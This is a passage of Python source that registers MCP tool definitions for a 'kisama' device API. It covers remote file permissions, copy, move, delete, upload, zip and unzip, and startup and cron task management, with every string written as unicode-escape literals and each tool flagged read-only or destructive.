codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8def\\u5f84\\u5217\\u8868', 'unicode_escape')}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0073', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u0074\\u0079', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u0074\\u0079\\u005f\\u0073\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u8bbe\\u7f6e\\u8fdc\\u7a0b\\u8def\\u5f84\\u6743\\u9650\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u0065\\u0072\\u006d\\u0069\\u0073\\u0073\\u0069\\u006f\\u006e\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0069\\u0074\\u0069\\u006f\\u006e\\u0061\\u006c\\u0050\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8def\\u5f84\\u5230\\u6743\\u9650\\u6a21\\u5f0f\\u0020\\u0028\\u5982\\u0020\\u0036\\u0034\\u0034\\u0029\\u0020\\u7684\\u6620\\u5c04', 'unicode_escape')}, codecs.decode('\\u0072\\u0065\\u0063\\u0075\\u0072\\u0073\\u0069\\u0076\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u662f\\u5426\\u9012\\u5f52', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0066\\u0061\\u0075\\u006c\\u0074', 'unicode_escape'): False}}, [codecs.decode('\\u0070\\u0065\\u0072\\u006d\\u0069\\u0073\\u0073\\u0069\\u006f\\u006e\\u0073', 'unicode_escape')], codecs.decode('\\u0050\\u0055\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u0074\\u0079', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u006d\\u006b\\u0064\\u0069\\u0072', 'unicode_escape'), codecs.decode('\\u65b0\\u5efa\\u8fdc\\u7a0b\\u76ee\\u5f55\\u0020\\u0028\\u5199\\u5165\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u65b0\\u76ee\\u5f55\\u8def\\u5f84', 'unicode_escape')}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u006e\\u0065\\u0077', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u006d\\u006f\\u0076\\u0065', 'unicode_escape'), codecs.decode('\\u79fb\\u52a8\\u002f\\u91cd\\u547d\\u540d\\u8fdc\\u7a0b\\u6587\\u4ef6\\u6216\\u76ee\\u5f55\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u006d\\u0061\\u0070\\u0070\\u0069\\u006e\\u0067', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0069\\u0074\\u0069\\u006f\\u006e\\u0061\\u006c\\u0050\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6e90\\u8def\\u5f84\\u5230\\u76ee\\u6807\\u8def\\u5f84\\u7684\\u6620\\u5c04', 'unicode_escape')}}, [codecs.decode('\\u006d\\u0061\\u0070\\u0070\\u0069\\u006e\\u0067', 'unicode_escape')], codecs.decode('\\u0050\\u0055\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065', 'unicode_escape'), body_mode=codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'), body_field=codecs.decode('\\u006d\\u0061\\u0070\\u0070\\u0069\\u006e\\u0067', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0063\\u006f\\u0070\\u0079', 'unicode_escape'), codecs.decode('\\u590d\\u5236\\u8fdc\\u7a0b\\u6587\\u4ef6\\u6216\\u76ee\\u5f55\\u0020\\u0028\\u5199\\u5165\\u0029', 'unicode_escape'), {codecs.decode('\\u006d\\u0061\\u0070\\u0070\\u0069\\u006e\\u0067', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0069\\u0074\\u0069\\u006f\\u006e\\u0061\\u006c\\u0050\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6e90\\u8def\\u5f84\\u5230\\u76ee\\u6807\\u8def\\u5f84\\u7684\\u6620\\u5c04', 'unicode_escape')}}, [codecs.decode('\\u006d\\u0061\\u0070\\u0070\\u0069\\u006e\\u0067', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0063\\u0070', 'unicode_escape'), body_mode=codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'), body_field=codecs.decode('\\u006d\\u0061\\u0070\\u0070\\u0069\\u006e\\u0067', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0064\\u0065\\u006c\\u0065\\u0074\\u0065', 'unicode_escape'), codecs.decode('\\u5220\\u9664\\u8fdc\\u7a0b\\u6587\\u4ef6\\u6216\\u76ee\\u5f55\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u5f85\\u5220\\u9664\\u8def\\u5f84\\u5217\\u8868', 'unicode_escape')}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0073', 'unicode_escape')], codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0075\\u0070\\u006c\\u006f\\u0061\\u0064', 'unicode_escape'), codecs.decode('\\u4e0a\\u4f20\\u6587\\u4ef6\\u5185\\u5bb9\\u0020\\u0028\\u0062\\u0061\\u0073\\u0065\\u0036\\u0034\\u002c\\u0020\\u652f\\u6301\\u5206\\u5757\\u0029\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u76ee\\u6807\\u76ee\\u5f55\\u6216\\u6587\\u4ef6\\u8def\\u5f84', 'unicode_escape')}, codecs.decode('\\u0066\\u0069\\u006c\\u0065\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6587\\u4ef6\\u540d\\u0020\\u0028\\u0070\\u0061\\u0074\\u0068\\u0020\\u4e3a\\u76ee\\u5f55\\u65f6\\u5fc5\\u586b\\u0029', 'unicode_escape')}, codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6587\\u4ef6\\u5185\\u5bb9\\u0020\\u0062\\u0061\\u0073\\u0065\\u0036\\u0034', 'unicode_escape')}, codecs.decode('\\u0063\\u0068\\u0075\\u006e\\u006b\\u005f\\u0069\\u0064', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u5206\\u5757\\u7d22\\u5f15\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}, codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0063\\u0068\\u0075\\u006e\\u006b\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u603b\\u5206\\u5757\\u6570\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0064\\u006f\\u0077\\u006e\\u006c\\u006f\\u0061\\u0064', 'unicode_escape'), codecs.decode('\\u4e0b\\u8f7d\\u8fdc\\u7a0b\\u6587\\u4ef6\\u0020\\u0028\\u8fd4\\u56de\\u0020\\u0062\\u0061\\u0073\\u0065\\u0036\\u0034\\u0020\\u5185\\u5bb9\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6587\\u4ef6\\u8def\\u5f84', 'unicode_escape')}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0064\\u006f\\u0077\\u006e\\u006c\\u006f\\u0061\\u0064', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u007a\\u0069\\u0070', 'unicode_escape'), codecs.decode('\\u521b\\u5efa\\u6216\\u8986\\u76d6\\u0020\\u005a\\u0049\\u0050\\u0020\\u538b\\u7f29\\u5305\\u0020\\u0028\\u5199\\u5165\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u76ee\\u6807\\u0020\\u007a\\u0069\\u0070\\u0020\\u8def\\u5f84', 'unicode_escape')}, codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u5f85\\u538b\\u7f29\\u6761\\u76ee', 'unicode_escape')}, codecs.decode('\\u0066\\u006c\\u0061\\u0074', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u76ee\\u5f55\\u5185\\u5bb9\\u4e0d\\u5e26\\u9876\\u5c42\\u524d\\u7f00', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0066\\u0061\\u0075\\u006c\\u0074', 'unicode_escape'): False}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u007a\\u0069\\u0070', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0075\\u006e\\u007a\\u0069\\u0070', 'unicode_escape'), codecs.decode('\\u89e3\\u538b\\u0020\\u005a\\u0049\\u0050\\u0020\\u538b\\u7f29\\u5305\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u007a\\u0069\\u0070\\u0020\\u8def\\u5f84', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0074\\u005f\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u89e3\\u538b\\u76ee\\u6807\\u76ee\\u5f55\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}, codecs.decode('\\u006f\\u0076\\u0065\\u0072\\u0077\\u0072\\u0069\\u0074\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u662f\\u5426\\u8986\\u76d6\\u5df2\\u6709\\u6587\\u4ef6', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0066\\u0061\\u0075\\u006c\\u0074', 'unicode_escape'): True}, codecs.decode('\\u0065\\u006e\\u0074\\u0072\\u0069\\u0065\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u4ec5\\u89e3\\u538b\\u5339\\u914d\\u6761\\u76ee', 'unicode_escape')}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0075\\u006e\\u007a\\u0069\\u0070', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065\\u005f\\u0067\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u83b7\\u53d6\\u542f\\u52a8\\u4efb\\u52a1\\u5217\\u8868', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065\\u005f\\u0073\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u8bbe\\u7f6e\\u542f\\u52a8\\u4efb\\u52a1\\u6574\\u8868\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u542f\\u52a8\\u4efb\\u52a1\\u811a\\u672c\\u5217\\u8868', 'unicode_escape')}}, [codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), body_mode=codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'), body_field=codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065\\u005f\\u0065\\u0078\\u0065\\u0063\\u0075\\u0074\\u0065', 'unicode_escape'), codecs.decode('\\u624b\\u52a8\\u89e6\\u53d1\\u542f\\u52a8\\u4efb\\u52a1\\u6267\\u884c\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {}, [], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065\\u002f\\u0065\\u0078\\u0065\\u0063\\u0075\\u0074\\u0065', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u0063\\u0072\\u006f\\u006e\\u005f\\u0067\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u83b7\\u53d6\\u5b9a\\u65f6\\u4efb\\u52a1\\u6620\\u5c04', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u0063\\u0072\\u006f\\u006e\\u005f\\u0073\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u8bbe\\u7f6e\\u5b9a\\u65f6\\u4efb\\u52a1\\u6574\\u8868\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0069\\u0074\\u0069\\u006f\\u006e\\u0061\\u006c\\u0050\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0043\\u0072\\u006f\\u006e\\u0020\\u8868\\u8fbe\\u5f0f\\u5230\\u547d\\u4ee4\\u7684\\u6620\\u5c04', 'unicode_escape')}}, [codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'), body_mode=codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'), body_field=codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u83b7\\u53d6\\u4efb\\u52a1\\u6a21\\u5757\\u4e0e\\u6301\\u4e45\\u5316\\u72b6\\u6001', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u006c\\u006f\\u0067\\u005f\\u0067\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u67e5\\u8be2\\u4efb\\u52a1\\u6267\\u884c\\u65e5\\u5fd7', 'unicode_escape'), {codecs.decode('\\u006b\\u0069\\u006e\\u0064', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0065\\u006e\\u0075\\u006d', 'unicode_escape'): [codecs.decode('\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), codecs.decode('\\u0063\\u0072\\u006f\\u006e', 'unicode_escape')], 